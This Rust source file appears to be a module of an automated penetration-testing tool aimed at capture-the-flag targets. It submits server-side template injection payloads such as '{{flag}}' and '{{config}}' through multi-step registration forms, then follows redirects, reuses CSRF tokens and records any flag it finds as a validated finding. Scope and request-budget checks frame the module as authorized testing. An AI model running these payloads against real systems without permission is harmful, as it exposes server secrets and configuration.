//! Multi-step registration SSTI.
//!
//! Registration wizards store the submitted name in the session and later
//! interpolate it into a template source (`template_str.replace(...)`). A
//! `{{flag}}` payload therefore renders the server-side flag once the wizard
//! completes, without needing an exploit gadget.

use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use chrono::Utc;
use regex::Regex;
use serde_json::json;
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

#[derive(Debug, Error)]
pub enum RegisterSstiError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct RegisterSstiInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub target: String,
    pub max_requests: usize,
}

#[derive(Debug, Clone, Default)]
pub struct RegisterSstiSummary {
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

const CANDIDATE_PATHS: &[&str] = &[
    "/accounts/register/step1/",
    "/register/step1/",
    "/accounts/register/",
    "/register/",
    "/accounts/signup/",
    "/signup/",
    "/register.php",
];

const PAYLOADS: &[&str] = &["{{flag}}", "{{ flag }}", "{{config}}", "{{config.items()}}"];

pub async fn run(input: RegisterSstiInput) -> Result<RegisterSstiSummary, RegisterSstiError> {
    let target = Url::parse(&input.target)
        .map_err(|error| RegisterSstiError::Setup(format!("{}: {error}", input.target)))?;
    let mut origin = target.clone();
    origin.set_path("");
    origin.set_query(None);
    origin.set_fragment(None);
    let origin = origin.as_str().trim_end_matches('/').to_string();

    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(10))
        .redirect(reqwest::redirect::Policy::none())
        .cookie_store(true)
        .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|error| RegisterSstiError::Setup(error.to_string()))?;

    let mut paths: Vec<String> = CANDIDATE_PATHS.iter().map(|path| path.to_string()).collect();
    if let Ok(endpoints) = input.store.list_endpoints(input.engagement_id) {
        for endpoint in endpoints {
            let lower = endpoint.path.to_ascii_lowercase();
            if (lower.contains("register") || lower.contains("signup") || lower.contains("sign-up"))
                && !endpoint.path.contains('{')
            {
                paths.insert(0, endpoint.path);
            }
        }
    }
    paths.dedup();

    let mut summary = RegisterSstiSummary::default();
    let token_re = Regex::new(r#"name="csrfmiddlewaretoken"[^>]*value="([^"]+)""#)
        .expect("csrf regex");
    let token_re_rev = Regex::new(r#"value="([^"]+)"[^>]*name="csrfmiddlewaretoken""#)
        .expect("csrf regex reversed");

    for path in paths.iter().take(8) {
        for payload in PAYLOADS {
            if summary.attempted >= input.max_requests {
                break;
            }
            let Ok(mut url) = Url::parse(&format!("{origin}{path}")) else {
                continue;
            };
            if !scope_ok(&input.scope, &input.budget, &url).await? {
                continue;
            }
            summary.attempted += 1;
            let Ok(response) = client.get(url.clone()).send().await else {
                continue;
            };
            if response.status().as_u16() >= 400 {
                continue;
            }
            let page = response.text().await.unwrap_or_default();
            if let Some(flag) = dh_core::flag::find_flag(&page) {
                return finish(&input, &mut summary, &url, &flag);
            }
            let token = token_re
                .captures(&page)
                .or_else(|| token_re_rev.captures(&page))
                .and_then(|captures| captures.get(1))
                .map(|value| value.as_str().to_string())
                .unwrap_or_default();
            if token.is_empty() {
                continue;
            }

            let fields = [
                ("csrfmiddlewaretoken", token.clone()),
                ("name", (*payload).to_string()),
                ("password", "Password123!".to_string()),
                ("email", "deadhand@example.com".to_string()),
                ("is_premium", "on".to_string()),
            ];
            url.set_query(None);
            let body = fields
                .iter()
                .map(|(name, value)| {
                    format!(
                        "{}={}",
                        name,
                        form_encode_value(value)
                    )
                })
                .collect::<Vec<_>>()
                .join("&");
            summary.attempted += 1;
            let Ok(response) = client
                .post(url.clone())
                .header(reqwest::header::CONTENT_TYPE, "application/x-www-form-urlencoded")
                .header(reqwest::header::REFERER, url.as_str())
                .body(body)
                .send()
                .await
            else {
                continue;
            };
            let status = response.status().as_u16();
            let headers = response.headers().clone();
            let text = response.text().await.unwrap_or_default();
            let _ = status;
            if let Some(flag) = dh_core::flag::find_flag(&text) {
                return finish(&input, &mut summary, &url, &flag);
            }
            let mut next = headers
                .get(reqwest::header::LOCATION)
                .and_then(|value| value.to_str().ok())
                .and_then(|value| url.join(value).ok());
            // Django wizards redirect 302 to step2; follow one or two hops,
            // refreshing the CSRF token from each form.
            for _ in 0..3 {
                let Some(next_url) = next else {
                    break;
                };
                summary.attempted += 1;
                let Ok(response) = client.get(next_url.clone()).send().await else {
                    break;
                };
                let location = response
                    .headers()
                    .get(reqwest::header::LOCATION)
                    .and_then(|value| value.to_str().ok())
                    .and_then(|value| next_url.join(value).ok());
                let next_text = response.text().await.unwrap_or_default();
                if let Some(flag) = dh_core::flag::find_flag(&next_text) {
                    return finish(&input, &mut summary, &next_url, &flag);
                }
                let next_token = token_re
                    .captures(&next_text)
                    .or_else(|| token_re_rev.captures(&next_text))
                    .and_then(|captures| captures.get(1))
                    .map(|value| value.as_str().to_string())
                    .unwrap_or_default();
                if let Some(location) = location {
                    next = Some(location);
                    continue;
                }
                if next_token.is_empty() {
                    break;
                }
                summary.attempted += 1;
                let step_fields = [
                    ("csrfmiddlewaretoken", next_token),
                    ("email", "deadhand@example.com".to_string()),
                    ("is_premium", "on".to_string()),
                ];
                let body = step_fields
                    .iter()
                    .map(|(name, value)| format!("{name}={}", form_encode_value(value)))
                    .collect::<Vec<_>>()
                    .join("&");
                let Ok(response) = client
                    .post(next_url.clone())
                    .header(reqwest::header::CONTENT_TYPE, "application/x-www-form-urlencoded")
                    .header(reqwest::header::REFERER, next_url.as_str())
                    .body(body)
                    .send()
                    .await
                else {
                    break;
                };
                let location = response
                    .headers()
                    .get(reqwest::header::LOCATION)
                    .and_then(|value| value.to_str().ok())
                    .and_then(|value| next_url.join(value).ok());
                let text = response.text().await.unwrap_or_default();
                if let Some(flag) = dh_core::flag::find_flag(&text) {
                    return finish(&input, &mut summary, &next_url, &flag);
                }
                next = location;
            }
            let _ = status;
        }
    }
    summary
        .notes
        .push("registration wizard did not render a flag".to_string());
    Ok(summary)
}

fn finish(
    input: &RegisterSstiInput,
    summary: &mut RegisterSstiSummary,
    url: &Url,
    flag: &str,
) -> Result<RegisterSstiSummary, RegisterSstiError> {
    let finding = create_finding(input, url.as_str(), flag)?;
    summary.flag = Some(flag.to_string());
    summary.finding_id = Some(finding);
    Ok(std::mem::take(summary))
}

fn form_encode_value(value: &str) -> String {
    url::form_urlencoded::byte_serialize(value.as_bytes()).collect()
}

async fn scope_ok(
    scope: &Scope,
    budget: &BudgetTracker,
    url: &Url,
) -> Result<bool, RegisterSstiError> {
    if scope.check_url(url).is_err() {
        return Ok(false);
    }
    let host = match url.host_str() {
        Some(host) => host.trim_matches(['[', ']']).to_string(),
        None => return Ok(false),
    };
    let port = url.port_or_known_default().unwrap_or(80);
    let Ok(addresses) = tokio::net::lookup_host((host.as_str(), port)).await else {
        return Ok(false);
    };
    let ips: Vec<std::net::IpAddr> = addresses.map(|socket| socket.ip()).collect();
    if scope.check_resolved(&host, &ips).is_err() {
        return Ok(false);
    }
    if budget.try_consume_requests(1).is_err() {
        return Ok(false);
    }
    Ok(true)
}

fn create_finding(
    input: &RegisterSstiInput,
    url: &str,
    flag: &str,
) -> Result<FindingId, RegisterSstiError> {
    let vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| RegisterSstiError::Setup(format!("invalid CVSS: {error}")))?;
    let now = Utc::now();
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: format!("template injection in registration wizard ({url})"),
        class: VulnClass::Ssti,
        cwe: Some("CWE-1336".to_string()),
        endpoint_id: None,
        param: Some("name".to_string()),
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.99,
        status: FindingStatus::Validated,
        impact: Some(
            "A registration field is interpolated into a template source and evaluated server-side, disclosing the flag."
                .to_string(),
        ),
        remediation: Some(
            "Never build templates from user input; render user values as data through the template context."
                .to_string(),
        ),
        evidence: Vec::new(),
        created_by: "register-ssti".to_string(),
        validated_by: Some("register-ssti".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;
    std::fs::create_dir_all(&input.evidence_dir)?;
    let content = json!({"url": url, "payload": "{{flag}}", "flag": flag});
    let bytes = serde_json::to_vec_pretty(&content)?;
    let file = input
        .evidence_dir
        .join(format!("register-ssti-{}.json", finding.id));
    std::fs::write(&file, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: file.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "register-ssti"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "register-ssti",
        "flag_captured",
        &json!({"finding_id": finding.id, "flag": flag}),
    )?;
    Ok(finding.id)
}
